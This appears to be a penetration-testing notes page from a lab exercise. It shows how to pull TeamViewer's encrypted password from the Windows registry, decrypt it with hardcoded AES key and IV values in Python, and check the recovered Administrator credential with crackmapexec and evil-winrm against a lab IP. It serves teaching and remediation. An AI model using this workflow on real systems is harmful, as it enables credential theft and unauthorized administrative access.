---
description: Extract and decrypt a TeamViewer password stored in the Windows registry on older installations.
icon: desktop
hidden: true
noIndex: true
noRobotsIndex: true
tags:
  - teamviewer
  - registry-password
  - windows-credentials
  - windows-privilege-escalation
layout:
  tags:
    visible: false
---

# TeamViewer Registry Password

Some older TeamViewer versions store an encrypted password in the Windows registry. The objective is to identify the version, recover the AES value, decrypt it, and validate whether the credential is reusable.

## Identify the Process

```powershell
tasklist /svc
```

<figure><img src="../../.gitbook/assets/image (1255).png" alt="TeamViewer process identified in tasklist output"><figcaption></figcaption></figure>

## Locate the Registry Key

```powershell
cd HKLM:SOFTWARE/WOW6432Node/TeamViewer/Version7
(Get-ItemProperty .).SecurityPasswordAES
```

<figure><img src="../../.gitbook/assets/image (1257).png" alt="TeamViewer SecurityPasswordAES registry value"><figcaption></figcaption></figure>

## Decrypt the Value

```python
from Crypto.Cipher import AES

IV = b"\x01\x00\x01\x00\x67\x24\x4F\x43\x6E\x67\x62\xF2\x5E\xA8\xD7\x04"
key = b"\x06\x02\x00\x00\x00\xa4\x00\x00\x52\x53\x41\x31\x00\x04\x00\x00"
ciphertext = bytes([255,155,28,115,214,107,206,49,172,65,62,174,19,27,70,79,88,47,108,226,209,225,243,218,126,141,55,107,38,57,78,91])

decipher = AES.new(key, AES.MODE_CBC, IV)
print(decipher.decrypt(ciphertext).decode())
```

<figure><img src="../../.gitbook/assets/image (1258).png" alt="Decrypted TeamViewer password"><figcaption></figcaption></figure>

## Validate Access

```bash
crackmapexec smb 10.10.10.180 -u 'Administrator' -p '!R3m0te!'
```

<figure><img src="../../.gitbook/assets/image (1259).png" alt="SMB credential validation with CrackMapExec"><figcaption></figcaption></figure>

```bash
evil-winrm -i 10.10.10.180 -u 'Administrator' -p '!R3m0te!'
```

<figure><img src="../../.gitbook/assets/image (1260).png" alt="Evil-WinRM login with recovered TeamViewer password"><figcaption></figcaption></figure>

## Key Points

* Identify the exact TeamViewer version before applying a known decryption workflow.
* Check the registry for persistent third-party application secrets.
* Remediate by updating TeamViewer and avoiding reusable unattended-access passwords.
